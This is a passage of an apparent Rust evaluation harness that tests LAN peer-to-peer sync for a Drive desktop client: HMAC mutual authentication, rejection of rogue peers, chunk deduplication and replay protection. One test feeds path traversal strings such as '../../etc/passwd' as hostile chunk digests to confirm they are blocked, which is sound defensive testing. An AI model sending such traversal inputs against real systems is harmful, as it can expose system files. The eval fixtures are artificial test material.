use gdrive_desktop_core::{
    compute_audit_entry_hash, compute_client_response_mac, compute_server_challenge_mac,
    derive_workspace_auth_key, encode_lan_frame, export_audit_entries, format_utc_iso8601,
    generate_lan_nonce, index_file_for_lan_serve, is_rendered_csv_cell_formula_safe,
    is_valid_sha256_hex, md5_hex, parse_utc_iso8601, read_lan_frame, sanitize_csv_formula_cell,
    sha256_hex, verify_raw_audit_rows, write_lan_frame, AuditAction, AuditChainAnchor,
    AuditChainViolation, AuditExportFormat, AuditQueryFilter, CdcChunkStore, ComplianceAuditInput,
    ComplianceAuditLog, DiskSyncClient, DriveFile, DriveHttpClient, DriveHttpConfig,
    EncryptedVault, FastCdcConfig, FileCapabilities, GDriveError, LanFrameType, LanPeerConfig,
    LanPullAuditContext, LanSyncClient, LanSyncServer, SharedDrive, SharedDriveRole, SyncDb,
    SyncPlanConfig, VaultInitOptions, AUDIT_GENESIS_PREV_HASH, MAX_LAN_FRAME_LEN,
    MIN_CHUNK_GRANULARITY, REDACTED_SECRET,
};
use gdrive_desktop_parity::LiveMockDriveServer;
use rusqlite::Connection;
use std::collections::BTreeSet;
use std::fs;
use std::net::TcpStream;
use std::thread;
use std::time::Instant;
use tempfile::TempDir;

fn fast_http(base_url: &str) -> Result<DriveHttpClient, GDriveError> {
    let mut cfg = DriveHttpConfig::with_base_url(base_url);
    cfg.chunk_size = MIN_CHUNK_GRANULARITY;
    cfg.initial_backoff_ms = 2;
    cfg.max_backoff_ms = 20;
    cfg.max_retries = 3;
    cfg.timeout_secs = 10;
    DriveHttpClient::new(cfg)
}

fn deterministic_pseudo_random(len: usize, mut seed: u64) -> Vec<u8> {
    let mut out = Vec::with_capacity(len);
    while out.len() < len {
        seed = seed.wrapping_add(0x9e37_79b9_7f4a_7c15);
        let mut z = seed;
        z = (z ^ (z >> 30)).wrapping_mul(0xbf58_476d_1ce4_e5b9);
        z = (z ^ (z >> 27)).wrapping_mul(0x94d0_49bb_1331_11eb);
        z ^= z >> 31;
        out.extend_from_slice(&z.to_le_bytes());
    }
    out.truncate(len);
    out
}

pub fn eval_pass11_fixture(
    kind: &str,
    _fixture: serde_json::Value,
) -> Option<Result<(bool, String), Box<dyn std::error::Error>>> {
    match kind {
        "lan_sync_hmac_challenge_response_mutual_auth_handshake" => {
            Some(eval_219_lan_mutual_hmac_handshake())
        }
        "lan_sync_wrong_psk_and_unauthenticated_peer_rejected" => {
            Some(eval_220_lan_wrong_psk_and_unauth_rejected())
        }
        "lan_sync_full_file_pull_zero_drive_api_bytes" => {
            Some(eval_221_lan_full_pull_zero_wan_bytes())
        }
        "lan_sync_partial_delta_have_want_only_missing_chunks" => {
            Some(eval_222_lan_partial_delta_have_want())
        }
        "lan_sync_corrupt_chunk_sha256_rejected_over_tcp" => {
            Some(eval_223_lan_corrupt_chunk_rejected())
        }
        "lan_sync_duplicate_chunks_in_manifest_deduplicated_on_wire" => {
            Some(eval_224_lan_duplicate_chunks_deduped())
        }
        "lan_sync_empty_file_and_single_tiny_chunk_roundtrip" => {
            Some(eval_225_lan_empty_and_tiny_roundtrip())
        }
        "lan_sync_malicious_digest_path_traversal_blocked" => {
            Some(eval_226_lan_malicious_digest_blocked())
        }
        "lan_sync_concurrent_multi_peer_pulls_isolated_cas" => {
            Some(eval_227_lan_concurrent_multi_peer_pulls())
        }
        "lan_sync_partial_peer_availability_hybrid_wan_fallback" => {
            Some(eval_228_lan_partial_peer_hybrid_fallback())
        }
        "lan_sync_large_multimegabyte_fastcdc_streaming_pull" => {
            Some(eval_229_lan_large_multimegabyte_pull())
        }
        "lan_sync_cross_file_chunk_reuse_zero_retransfer" => {
            Some(eval_230_lan_cross_file_chunk_reuse())
        }
        "lan_sync_manifest_discovery_and_missing_file_error" => {
            Some(eval_231_lan_manifest_discovery_and_missing())
        }
        "lan_sync_replay_nonce_isolation_and_frame_validation" => {
            Some(eval_232_lan_replay_nonce_and_frames())
        }
        "lan_sync_persisted_cas_reopen_after_lan_pull" => Some(eval_233_lan_persisted_cas_reopen()),
        "lan_sync_with_live_http_drive_zero_wan_download_e2e" => {
            Some(eval_234_lan_live_http_zero_wan_e2e())
        }
        "audit_log_hash_chain_genesis_and_all_ten_actions" => {
            Some(eval_235_audit_genesis_all_ten_actions())
        }
        "audit_log_tampered_payload_field_detected" => {
            Some(eval_236_audit_tampered_payload_fields())
        }
        "audit_log_deleted_first_middle_and_renumbered_rows_detected" => {
            Some(eval_237_audit_deleted_rows_detected())
        }
        "audit_log_reordered_and_swapped_rows_detected" => {
            Some(eval_238_audit_reordered_rows_detected())
        }
        "audit_log_sqlite_append_only_triggers_block_update_delete" => {
            Some(eval_239_audit_sqlite_append_only_triggers())
        }
        "audit_log_tail_truncation_caught_by_chain_anchor" => {
            Some(eval_240_audit_tail_truncation_anchor())
        }
        "audit_log_filter_since_until_action_actor_and_path_prefix" => {
            Some(eval_241_audit_filter_since_action_actor_path())
        }
        "audit_log_export_json_jsonl_and_csv_roundtrip" => {
            Some(eval_242_audit_export_json_jsonl_csv())
        }
        "audit_log_csv_formula_injection_neutralized" => {
            Some(eval_243_audit_csv_formula_injection())
        }
        "audit_log_secret_redaction_and_chain_integrity" => {
            Some(eval_244_audit_secret_redaction_and_chain())
        }
        "audit_log_iso8601_utc_leap_year_and_epoch_parsing" => {
            Some(eval_245_audit_iso8601_utc_and_leap_years())
        }
        "audit_log_persistence_across_sqlite_wal_reopen_and_empty_chain" => {
            Some(eval_246_audit_persistence_reopen_and_empty())
        }
        "audit_log_live_sync_records_upload_download_trash_merge_conflict_acl" => {
            Some(eval_247_audit_live_sync_all_events())
        }
        "audit_log_vault_encrypt_and_lan_peer_pull_chain_integration" => {
            Some(eval_248_audit_vault_and_lan_pull_chain())
        }
        "audit_log_large_chain_5000_entries_append_and_verify" => {
            Some(eval_249_audit_large_chain_5000())
        }
        "pass11_full_stack_lan_sync_and_compliance_audit_e2e" => {
            Some(eval_250_pass11_full_stack_e2e())
        }
        _ => None,
    }
}

fn eval_219_lan_mutual_hmac_handshake() -> Result<(bool, String), Box<dyn std::error::Error>> {
    let tmp = TempDir::new()?;
    let cas_a = tmp.path().join("cas_a");
    let cfg = FastCdcConfig::compact();
    index_file_for_lan_serve(&cas_a, cfg, "hello_f1", b"hello authenticated LAN")?;

    let psk = "ULTRA-SECRET-WORKSPACE-PSK-219";
    let srv_cfg = LanPeerConfig::loopback("srv-node-1", "ws-219", psk);
    let dbg_srv = format!("{srv_cfg:?}");
    if dbg_srv.contains(psk) || !dbg_srv.contains("[REDACTED]") {
        return Ok((false, "LanPeerConfig Debug leaked PSK".into()));
    }

    let srv = LanSyncServer::start(&cas_a, cfg, srv_cfg)?;
    let client = LanSyncClient::new("cli-node-2", "ws-219", psk, 10)?;
    let dbg_cli = format!("{client:?}");
    if dbg_cli.contains(psk) || !dbg_cli.contains("[REDACTED]") {
        return Ok((false, "LanSyncClient Debug leaked PSK".into()));
    }

    let manifests = client.list_manifests(srv.addr(), None)?;
    let stats = srv.shutdown();
    let ok = manifests.len() == 1
        && manifests[0].file_id == "hello_f1"
        && stats.auth_successes == 1
        && stats.auth_failures == 0
        && stats.manifests_listed == 1;
    Ok((
        ok,
        format!(
            "mutual HMAC-SHA256 handshake ok (manifests={}, auth_ok={}, psk redacted)",
            manifests.len(),
            stats.auth_successes
        ),
    ))
}

fn eval_220_lan_wrong_psk_and_unauth_rejected() -> Result<(bool, String), Box<dyn std::error::Error>>
{
    let tmp = TempDir::new()?;
    let cas_a = tmp.path().join("cas_a");
    let cas_b = tmp.path().join("cas_b");
    let cfg = FastCdcConfig::compact();
    index_file_for_lan_serve(&cas_a, cfg, "secret_f", b"top-secret-payload")?;

    let srv = LanSyncServer::start(
        &cas_a,
        cfg,
        LanPeerConfig::loopback("srv", "ws-secure", "correct-psk-220"),
    )?;
    let addr = srv.addr();
    let mut store_b = CdcChunkStore::open(&cas_b, cfg)?;

    // 1. Wrong client PSK -> Auth error.
    let bad_psk_cli = LanSyncClient::new("cli", "ws-secure", "wrong-psk", 5)?;
    let r1 = bad_psk_cli.pull_file_by_id(addr, &mut store_b, "secret_f", None);
    let wrong_psk_rejected = matches!(r1, Err(GDriveError::Auth { .. }));

    // 2. Wrong workspace ID -> Auth error.
    let bad_ws_cli = LanSyncClient::new("cli", "wrong-ws", "correct-psk-220", 5)?;
    let r2 = bad_ws_cli.pull_file_by_id(addr, &mut store_b, "secret_f", None);
    let wrong_ws_rejected = matches!(r2, Err(GDriveError::Auth { .. }));

    // 3. Unauthenticated bypass straight to HaveWantReq -> rejected with Error frame.
    let mut raw = TcpStream::connect(addr)?;
    let payload = serde_json::to_vec(&serde_json::json!({
        "have_digests": [],
        "want_digests": [sha256_hex(b"top-secret-payload")]
    }))?;
    write_lan_frame(&mut raw, LanFrameType::HaveWantReq, &payload)?;
    let (ft, err_bytes) = read_lan_frame(&mut raw)?;
    let bypass_rejected = ft == LanFrameType::Error
        && String::from_utf8_lossy(&err_bytes).contains("unauthenticated");

    let stats = srv.shutdown();

    // 4. Rogue server with wrong PSK -> client rejects mutual challenge MAC before sending ClientAuth!
    let mut rogue_cfg = LanPeerConfig::loopback("rogue-srv", "ws-secure", "correct-psk-220");
    rogue_cfg.inject_wrong_server_psk = Some("evil-server-psk".into());
    let rogue_srv = LanSyncServer::start(&cas_a, cfg, rogue_cfg)?;
    let good_cli = LanSyncClient::new("cli", "ws-secure", "correct-psk-220", 5)?;
    let r4 = good_cli.list_manifests(rogue_srv.addr(), None);
    let rogue_srv_rejected = matches!(r4, Err(GDriveError::Auth { .. }));
    rogue_srv.shutdown();

    let ok = wrong_psk_rejected
        && wrong_ws_rejected
        && bypass_rejected
        && rogue_srv_rejected
        && stats.auth_successes == 0
        && stats.bytes_served == 0;
    Ok((
        ok,
        format!(
            "rejected wrong_psk={wrong_psk_rejected}, wrong_ws={wrong_ws_rejected}, unauth_bypass={bypass_rejected}, rogue_srv={rogue_srv_rejected}, bytes_served={}",
            stats.bytes_served
        ),
    ))
}

fn eval_221_lan_full_pull_zero_wan_bytes() -> Result<(bool, String), Box<dyn std::error::Error>> {
    let tmp = TempDir::new()?;
    let cas_a = tmp.path().join("cas_a");
    let cas_b = tmp.path().join("cas_b");
    let cfg = FastCdcConfig::compact();
    let data = deterministic_pseudo_random(192 * 1024, 0x2210_cafe);
    index_file_for_lan_serve(&cas_a, cfg, "video_clip", &data)?;

    let srv = LanSyncServer::start(
        &cas_a,
        cfg,
        LanPeerConfig::loopback("peer-a", "ws-221", "psk-221"),
    )?;
    let cli = LanSyncClient::new("peer-b", "ws-221", "psk-221", 10)?;
    let mut store_b = CdcChunkStore::open(&cas_b, cfg)?;
    let out_file = tmp.path().join("reconstructed.bin");
    let (rep, bytes) =
        cli.pull_file_by_id(srv.addr(), &mut store_b, "video_clip", Some(&out_file))?;
    let stats = srv.shutdown();

    let ok = rep.fully_reconstructed
        && rep.drive_api_bytes_downloaded == 0
        && rep.wan_offload_bps == 10_000
        && rep.reconstructed_size == data.len() as u64
        && bytes.as_deref() == Some(data.as_slice())
        && fs::read(&out_file)? == data
        && stats.bytes_served == data.len() as u64;
    Ok((
        ok,
        format!(
            "full LAN pull reconstructed {} bytes ({} chunks) with 0 Drive API bytes (100% WAN offload)",
            rep.reconstructed_size, rep.lan_pulled_chunks
        ),
    ))
}

fn eval_222_lan_partial_delta_have_want() -> Result<(bool, String), Box<dyn std::error::Error>> {
    let tmp = TempDir::new()?;
    let cas_a = tmp.path().join("cas_a");
    let cas_b = tmp.path().join("cas_b");
    let cfg = FastCdcConfig::compact();

    let v1 = deterministic_pseudo_random(256 * 1024, 0x2220_beef);
    let mut v2 = Vec::with_capacity(v1.len() + 2048);
    v2.extend_from_slice(&v1[..128 * 1024]);
    v2.extend_from_slice(&[0xEEu8; 2048]);
    v2.extend_from_slice(&v1[128 * 1024..]);

    let mut store_a = CdcChunkStore::open(&cas_a, cfg)?;
    store_a.put_file("archive_v1", &v1)?;
    store_a.put_file("archive_v2", &v2)?;
    store_a.save_index()?;

    // Peer B already has v1 locally.
    let mut store_b = CdcChunkStore::open(&cas_b, cfg)?;
    store_b.put_file("archive_v1", &v1)?;
    store_b.save_index()?;

    let srv = LanSyncServer::start(
        &cas_a,
        cfg,
        LanPeerConfig::loopback("peer-a", "ws-222", "psk-222"),
    )?;
    let cli = LanSyncClient::new("peer-b", "ws-222", "psk-222", 10)?;
    let (rep, bytes) = cli.pull_file_by_id(srv.addr(), &mut store_b, "archive_v2", None)?;
    srv.shutdown();

    let reuse_pct = (rep.local_reused_bytes as f64 / v2.len() as f64) * 100.0;
    let ok = rep.fully_reconstructed
        && rep.drive_api_bytes_downloaded == 0
        && rep.wan_offload_bps == 10_000
        && rep.local_have_chunks >= 20
        && rep.lan_pulled_chunks <= 4
        && reuse_pct >= 85.0
        && bytes.as_deref() == Some(v2.as_slice());
    Ok((
        ok,
        format!(
            "delta HAVE/WANT reused {}/{} chunks ({:.1}% local bytes), pulled only {} chunks ({} LAN bytes), 0 WAN bytes",
            rep.local_have_chunks,
            rep.unique_chunks,
            reuse_pct,
            rep.lan_pulled_chunks,
            rep.lan_bytes_received
        ),
    ))
}

fn eval_223_lan_corrupt_chunk_rejected() -> Result<(bool, String), Box<dyn std::error::Error>> {
    let tmp = TempDir::new()?;
    let cas_a = tmp.path().join("cas_a");
    let cas_b = tmp.path().join("cas_b");
    let cfg = FastCdcConfig::compact();
    let data = deterministic_pseudo_random(64 * 1024, 0x2230_1234);
    let manifest = index_file_for_lan_serve(&cas_a, cfg, "critical_db", &data)?;
    let victim_digest = manifest.chunks[manifest.chunks.len() / 2]
        .sha256_hex
        .clone();

    let mut srv_cfg = LanPeerConfig::loopback("peer-a", "ws-223", "psk-223");
    srv_cfg.inject_corrupt_chunk = Some(victim_digest.clone());
    let srv = LanSyncServer::start(&cas_a, cfg, srv_cfg)?;

    let cli = LanSyncClient::new("peer-b", "ws-223", "psk-223", 10)?;
    let mut store_b = CdcChunkStore::open(&cas_b, cfg)?;
    let err = cli.pull_file_by_id(srv.addr(), &mut store_b, "critical_db", None);
    srv.shutdown();

    let rejected = matches!(err, Err(GDriveError::ChecksumMismatch { .. }));
    let clean_cas = !store_b.has_chunk(&victim_digest)
        && !store_b.chunk_path(&victim_digest).exists()
        && store_b.manifest("critical_db").is_none();
    Ok((
        rejected && clean_cas,
        format!("corrupt wire chunk {victim_digest:.12}... rejected with ChecksumMismatch; zero corrupt bytes written to CAS"),
    ))
}

fn eval_224_lan_duplicate_chunks_deduped() -> Result<(bool, String), Box<dyn std::error::Error>> {
    let tmp = TempDir::new()?;
    let cas_a = tmp.path().join("cas_a");
    let cas_b = tmp.path().join("cas_b");
    let cfg = FastCdcConfig::compact();

    // Repeat the exact same 32 KiB block 8 times -> manifest has duplicate chunk digests!
    let block = deterministic_pseudo_random(32 * 1024, 0x2240_9999);
    let mut repeated = Vec::with_capacity(block.len() * 8);
    for _ in 0..8 {
        repeated.extend_from_slice(&block);
    }
    index_file_for_lan_serve(&cas_a, cfg, "repeated_img", &repeated)?;

    let srv = LanSyncServer::start(
        &cas_a,
        cfg,
        LanPeerConfig::loopback("peer-a", "ws-224", "psk-224"),
    )?;
    let cli = LanSyncClient::new("peer-b", "ws-224", "psk-224", 10)?;
    let mut store_b = CdcChunkStore::open(&cas_b, cfg)?;
    let (rep, bytes) = cli.pull_file_by_id(srv.addr(), &mut store_b, "repeated_img", None)?;
    srv.shutdown();

    let ok = rep.fully_reconstructed
        && rep.total_chunks > rep.unique_chunks
        && rep.lan_pulled_chunks == rep.unique_chunks
        && rep.lan_bytes_received < (repeated.len() as u64) / 2
        && bytes.as_deref() == Some(repeated.as_slice());
    Ok((
        ok,
        format!(
            "manifest spans={} deduplicated to {} unique wire chunks ({} LAN bytes vs {} reconstructed bytes)",
            rep.total_chunks, rep.unique_chunks, rep.lan_bytes_received, rep.reconstructed_size
        ),
    ))
}

fn eval_225_lan_empty_and_tiny_roundtrip() -> Result<(bool, String), Box<dyn std::error::Error>> {
    let tmp = TempDir::new()?;
    let cas_a = tmp.path().join("cas_a");
    let cas_b = tmp.path().join("cas_b");
    let cfg = FastCdcConfig::compact();

    let mut store_a = CdcChunkStore::open(&cas_a, cfg)?;
    store_a.put_file("empty_f", b"")?;
    store_a.put_file("tiny_f", b"tiny-17-byte-data")?;
    store_a.save_index()?;

    let srv = LanSyncServer::start(
        &cas_a,
        cfg,
        LanPeerConfig::loopback("peer-a", "ws-225", "psk-225"),
    )?;
    let cli = LanSyncClient::new("peer-b", "ws-225", "psk-225", 10)?;
    let mut store_b = CdcChunkStore::open(&cas_b, cfg)?;

    let (rep_e, bytes_e) = cli.pull_file_by_id(srv.addr(), &mut store_b, "empty_f", None)?;
    let (rep_t, bytes_t) = cli.pull_file_by_id(srv.addr(), &mut store_b, "tiny_f", None)?;
    srv.shutdown();

    let ok = rep_e.fully_reconstructed
        && rep_e.reconstructed_size == 0
        && rep_e.wan_offload_bps == 10_000
        && bytes_e.as_deref() == Some(&b""[..])
        && rep_t.fully_reconstructed
        && rep_t.reconstructed_size == 17
        && bytes_t.as_deref() == Some(&b"tiny-17-byte-data"[..]);
    Ok((
        ok,
        "0-byte empty file and 17-byte tiny file reconstructed cleanly over LAN TCP".into(),
    ))
}

fn eval_226_lan_malicious_digest_blocked() -> Result<(bool, String), Box<dyn std::error::Error>> {
    let tmp = TempDir::new()?;
    let cas_a = tmp.path().join("cas_a");
    let cas_b = tmp.path().join("cas_b");
    let cfg = FastCdcConfig::compact();
    index_file_for_lan_serve(&cas_a, cfg, "legit", b"safe-content")?;

    let srv = LanSyncServer::start(
        &cas_a,
        cfg,
        LanPeerConfig::loopback("peer-a", "ws-226", "psk-226"),
    )?;
    let cli = LanSyncClient::new("peer-b", "ws-226", "psk-226", 5)?;
    let mut store_b = CdcChunkStore::open(&cas_b, cfg)?;

    let evil_digests = [
        "../../etc/passwd".to_string(),
        "A".repeat(64),
        "short".to_string(),
        format!("{}../", "a".repeat(61)),
    ];
    let mut all_blocked = true;
    for bad in &evil_digests {
        if is_valid_sha256_hex(bad) {
            all_blocked = false;
        }
        if !matches!(
            cli.pull_chunks(srv.addr(), &mut store_b, std::slice::from_ref(bad)),
            Err(GDriveError::PathTraversal { .. })
        ) {
            all_blocked = false;
        }
    }

    // Also test oversized frame header rejection before allocation.
    let mut evil_hdr = vec![LanFrameType::HaveWantReq as u8];
    evil_hdr.extend_from_slice(&((MAX_LAN_FRAME_LEN as u32) + 4096).to_be_bytes());
    let mut cur = std::io::Cursor::new(evil_hdr);
    let oversized_blocked = matches!(read_lan_frame(&mut cur), Err(GDriveError::Protocol(_)));

    srv.shutdown();
    Ok((
        all_blocked && oversized_blocked,
        "path-traversal digests, uppercase/short hashes, and oversized wire frames strictly blocked"
            .into(),
    ))
}

fn eval_227_lan_concurrent_multi_peer_pulls() -> Result<(bool, String), Box<dyn std::error::Error>>
{
    let tmp = TempDir::new()?;
    let cas_a = tmp.path().join("cas_a");
    let cfg = FastCdcConfig::compact();

    let mut expected = Vec::new();
    let mut store_a = CdcChunkStore::open(&cas_a, cfg)?;
    for idx in 0..4usize {
        let fid = format!("shared_asset_{idx}");
        let payload = deterministic_pseudo_random(48 * 1024, 0x2270 + idx as u64);
        store_a.put_file(&fid, &payload)?;
        expected.push((fid, payload));
    }
    store_a.save_index()?;

    let srv = LanSyncServer::start(
        &cas_a,
        cfg,
        LanPeerConfig::loopback("hub-peer", "ws-227", "psk-227"),
    )?;
    let addr = srv.addr();

    let mut handles = Vec::new();
    for (idx, (fid, payload)) in expected.into_iter().enumerate() {
        let cas_peer = tmp.path().join(format!("peer_cas_{idx}"));
        handles.push(thread::spawn(move || -> Result<bool, String> {
            let cli = LanSyncClient::new(format!("worker-{idx}"), "ws-227", "psk-227", 15)
                .map_err(|e| e.to_string())?;
            let mut st = CdcChunkStore::open(&cas_peer, cfg).map_err(|e| e.to_string())?;
            let (rep, bytes) = cli
                .pull_file_by_id(addr, &mut st, &fid, None)
                .map_err(|e| e.to_string())?;
            Ok(rep.fully_reconstructed
                && rep.drive_api_bytes_downloaded == 0
                && bytes.as_deref() == Some(payload.as_slice()))
        }));
    }

    let mut all_ok = true;
    for h in handles {
        match h.join() {
            Ok(Ok(true)) => {}
            _ => all_ok = false,
        }
    }
    let stats = srv.shutdown();
    let ok = all_ok && stats.auth_successes == 4 && stats.auth_failures == 0;
    Ok((
        ok,
        format!(
            "4 concurrent isolated LAN peer pulls verified (auth_ok={}, chunks_served={})",
            stats.auth_successes, stats.chunks_served
        ),
    ))
}

fn eval_228_lan_partial_peer_hybrid_fallback() -> Result<(bool, String), Box<dyn std::error::Error>>
{
    let tmp = TempDir::new()?;
    let cas_a = tmp.path().join("cas_a");
    let cas_b = tmp.path().join("cas_b");
    let cas_origin = tmp.path().join("cas_origin");
    let cfg = FastCdcConfig::compact();

    let full_data = deterministic_pseudo_random(128 * 1024, 0x2280_aaaa);
    let manifest = index_file_for_lan_serve(&cas_origin, cfg, "hybrid_f", &full_data)?;
    let split = manifest.chunks.len() / 2;

    // Seed Peer A with only the first half of the chunks!
    let origin_store = CdcChunkStore::open(&cas_origin, cfg)?;
    let mut store_a = CdcChunkStore::open(&cas_a, cfg)?;
    for span in &manifest.chunks[..split] {
        let bytes = origin_store.read_verified_chunk(&span.sha256_hex)?.unwrap();
        store_a.put_verified_chunk(&span.sha256_hex, &bytes)?;
    }
    store_a.save_index()?;

    // Seed full file on LiveMockDriveServer as WAN fallback for missing tail chunks.
    let drive = LiveMockDriveServer::start()?;
    drive.seed_file(
        DriveFile::regular("hybrid_f", "hybrid.bin", md5_hex(&full_data))
            .with_size(full_data.len() as u64),
        full_data.clone(),
    );

    let srv = LanSyncServer::start(
        &cas_a,
        cfg,
        LanPeerConfig::loopback("partial-peer", "ws-228", "psk-228"),
    )?;
    let cli = LanSyncClient::new("pull-peer", "ws-228", "psk-228", 10)?;
    let mut store_b = CdcChunkStore::open(&cas_b, cfg)?;

    let (rep, partial_bytes) = cli.pull_manifest_file(srv.addr(), &mut store_b, &manifest, None)?;
    srv.shutdown();

    // Complete missing chunks via HTTP Range download from Drive v3!
    let http = fast_http(&drive.base_url())?;
    let mut wan_bytes = 0u64;
    let missing_set: BTreeSet<&str> = rep
        .missing_on_peer_digests
        .iter()
        .map(String::as_str)
        .collect();
    for span in &manifest.chunks {
        if missing_set.contains(span.sha256_hex.as_str()) {
            let range_bytes = http.download_range_bytes("hybrid_f", span.offset, span.length)?;
            store_b.put_verified_chunk(&span.sha256_hex, &range_bytes)?;
            wan_bytes = wan_bytes.saturating_add(range_bytes.len() as u64);
        }
    }
    store_b.register_manifest(manifest.clone())?;
    let reconstructed = store_b.reconstruct_file("hybrid_f")?;

    let ok = !rep.fully_reconstructed
        && partial_bytes.is_none()
        && rep.lan_pulled_chunks > 0
        && rep.missing_on_peer_chunks > 0
        && rep.wan_offload_bps > 0
        && rep.wan_offload_bps < 10_000
        && wan_bytes < full_data.len() as u64
        && reconstructed == full_data;
    Ok((
        ok,
        format!(
            "hybrid LAN+WAN: pulled {} chunks over LAN ({:.1}% offload), fetched only {} missing chunks ({} bytes) via Drive HTTP Range",
            rep.lan_pulled_chunks,
            rep.wan_offload_bps as f64 / 100.0,
            rep.missing_on_peer_chunks,
            wan_bytes
        ),
    ))
}

fn eval_229_lan_large_multimegabyte_pull() -> Result<(bool, String), Box<dyn std::error::Error>> {
    let tmp = TempDir::new()?;
    let cas_a = tmp.path().join("cas_a");
    let cas_b = tmp.path().join("cas_b");
    let cfg = FastCdcConfig::default();

    let payload = deterministic_pseudo_random(2 * 1024 * 1024, 0x2290_feed);
    index_file_for_lan_serve(&cas_a, cfg, "large_2mib", &payload)?;

    let srv = LanSyncServer::start(
        &cas_a,
        cfg,
        LanPeerConfig::loopback("srv-2m", "ws-229", "psk-229"),
    )?;
    let cli = LanSyncClient::new("cli-2m", "ws-229", "psk-229", 30)?;
    let mut store_b = CdcChunkStore::open(&cas_b, cfg)?;

    let t0 = Instant::now();
    let (rep, bytes) = cli.pull_file_by_id(srv.addr(), &mut store_b, "large_2mib", None)?;
    let elapsed_ms = t0.elapsed().as_millis();
    srv.shutdown();

    // Generous 15s cap for unoptimized 2-core Ubuntu debug CI runners.
    let ok = rep.fully_reconstructed
        && rep.drive_api_bytes_downloaded == 0
        && rep.wan_offload_bps == 10_000
        && bytes.as_deref() == Some(payload.as_slice())
        && elapsed_ms < 15_000;
    Ok((
        ok,
        format!(
            "2 MiB FastCDC LAN pull ({} chunks) verified in {} ms with 0 WAN bytes",
            rep.lan_pulled_chunks, elapsed_ms
        ),
    ))
}

fn eval_230_lan_cross_file_chunk_reuse() -> Result<(bool, String), Box<dyn std::error::Error>> {
    let tmp = TempDir::new()?;
    let cas_a = tmp.path().join("cas_a");
    let cas_b = tmp.path().join("cas_b");
    let cfg = FastCdcConfig::compact();

    let shared_core = deterministic_pseudo_random(180 * 1024, 0x2300_abcd);
    let mut file_a = b"HEADER_ALPHA_0001".to_vec();
    file_a.extend_from_slice(&shared_core);
    let mut file_b = b"HEADER_BETA__0002".to_vec();
    file_b.extend_from_slice(&shared_core);

    let mut store_a = CdcChunkStore::open(&cas_a, cfg)?;
    store_a.put_file("release_a", &file_a)?;
    store_a.put_file("release_b", &file_b)?;
    store_a.save_index()?;

    let srv = LanSyncServer::start(
        &cas_a,
        cfg,
        LanPeerConfig::loopback("srv", "ws-230", "psk-230"),
    )?;
    let cli = LanSyncClient::new("cli", "ws-230", "psk-230", 10)?;
    let mut store_b = CdcChunkStore::open(&cas_b, cfg)?;

    let (rep_a, _) = cli.pull_file_by_id(srv.addr(), &mut store_b, "release_a", None)?;
    let (rep_b, bytes_b) = cli.pull_file_by_id(srv.addr(), &mut store_b, "release_b", None)?;
    srv.shutdown();

    let ok = rep_a.fully_reconstructed
        && rep_b.fully_reconstructed
        && rep_b.local_have_chunks >= rep_b.unique_chunks.saturating_sub(2)
        && rep_b.lan_pulled_chunks <= 2
        && bytes_b.as_deref() == Some(file_b.as_slice());
    Ok((
        ok,
        format!(
            "cross-file reuse: File B reused {}/{} chunks locally and pulled only {} delta chunk(s) over LAN",
            rep_b.local_have_chunks, rep_b.unique_chunks, rep_b.lan_pulled_chunks
        ),
    ))
}

fn eval_231_lan_manifest_discovery_and_missing(
) -> Result<(bool, String), Box<dyn std::error::Error>> {
    let tmp = TempDir::new()?;
    let cas_a = tmp.path().join("cas_a");
    let cas_b = tmp.path().join("cas_b");
    let cfg = FastCdcConfig::compact();

    let mut store_a = CdcChunkStore::open(&cas_a, cfg)?;
    store_a.put_file("f_alpha", b"alpha-body")?;
    store_a.put_file("f_beta", b"beta-body")?;
    store_a.save_index()?;

    let srv = LanSyncServer::start(
        &cas_a,
        cfg,
        LanPeerConfig::loopback("srv", "ws-231", "psk-231"),
    )?;
    let cli = LanSyncClient::new("cli", "ws-231", "psk-231", 10)?;
    let mut store_b = CdcChunkStore::open(&cas_b, cfg)?;

    let all = cli.list_manifests(srv.addr(), None)?;
    let one = cli.list_manifests(srv.addr(), Some("f_beta"))?;
    let missing_err = cli.pull_file_by_id(srv.addr(), &mut store_b, "does_not_exist", None);
    srv.shutdown();

    let ok = all.len() == 2
        && all[0].file_id == "f_alpha"
        && all[1].file_id == "f_beta"
        && one.len() == 1
        && one[0].file_id == "f_beta"
        && matches!(missing_err, Err(GDriveError::NotFound(_)));
    Ok((
        ok,
        "deterministic manifest discovery (all + filtered) and NotFound for missing file_id verified"
            .into(),
    ))
}

fn eval_232_lan_replay_nonce_and_frames() -> Result<(bool, String), Box<dyn std::error::Error>> {
    let tmp = TempDir::new()?;
    let cas_a = tmp.path().join("cas_a");
    let cfg = FastCdcConfig::compact();
    index_file_for_lan_serve(&cas_a, cfg, "f_replay", b"replay-guard")?;

    let psk = "replay-psk-232";
    let srv = LanSyncServer::start(&cas_a, cfg, LanPeerConfig::loopback("srv-r", "ws-232", psk))?;
    let addr = srv.addr();

    // Connection 1: capture a valid client_mac for session 1.
    let key = derive_workspace_auth_key("ws-232", psk);
    let cn1 = generate_lan_nonce();
    let sn1 = generate_lan_nonce();
    let stale_mac = compute_client_response_mac(&key, "ws-232", "cli-r", "srv-r", &sn1, &cn1);
    let smac = compute_server_challenge_mac(&key, "ws-232", "srv-r", "cli-r", &cn1, &sn1);
    if stale_mac == smac {
        return Ok((
            false,
            "server and client HMAC domain separation broken".into(),
        ));
    }

    // Connection 2: replay stale_mac against server's fresh challenge nonce -> MUST be rejected!
    let mut raw = TcpStream::connect(addr)?;
    let hello = serde_json::to_vec(&serde_json::json!({
        "magic": "GDLAN1",
        "version": 1,
        "peer_id": "cli-r",
        "workspace_id": "ws-232",
        "client_nonce_hex": gdrive_desktop_core::hex_encode(&cn1),
    }))?;
    write_lan_frame(&mut raw, LanFrameType::ClientHello, &hello)?;
    let (ch_ft, _ch_payload) = read_lan_frame(&mut raw)?;
    let replay_auth = serde_json::to_vec(&serde_json::json!({
        "client_mac_hex": gdrive_desktop_core::hex_encode(&stale_mac),
    }))?;
    write_lan_frame(&mut raw, LanFrameType::ClientAuth, &replay_auth)?;
    let (res_ft, res_payload) = read_lan_frame(&mut raw)?;

    // Also test frame encode/decode & unknown frame type rejection.
    let mut bad_ft_wire = encode_lan_frame(LanFrameType::Bye, b"")?;
    bad_ft_wire[0] = 0xFE;
    let unknown_ft_err = read_lan_frame(&mut std::io::Cursor::new(bad_ft_wire)).is_err();

    let stats = srv.shutdown();
    let ok = ch_ft == LanFrameType::ServerChallenge
        && res_ft == LanFrameType::Error
        && String::from_utf8_lossy(&res_payload).contains("auth_failed")
        && unknown_ft_err
        && stats.auth_failures == 1;
    Ok((
        ok,
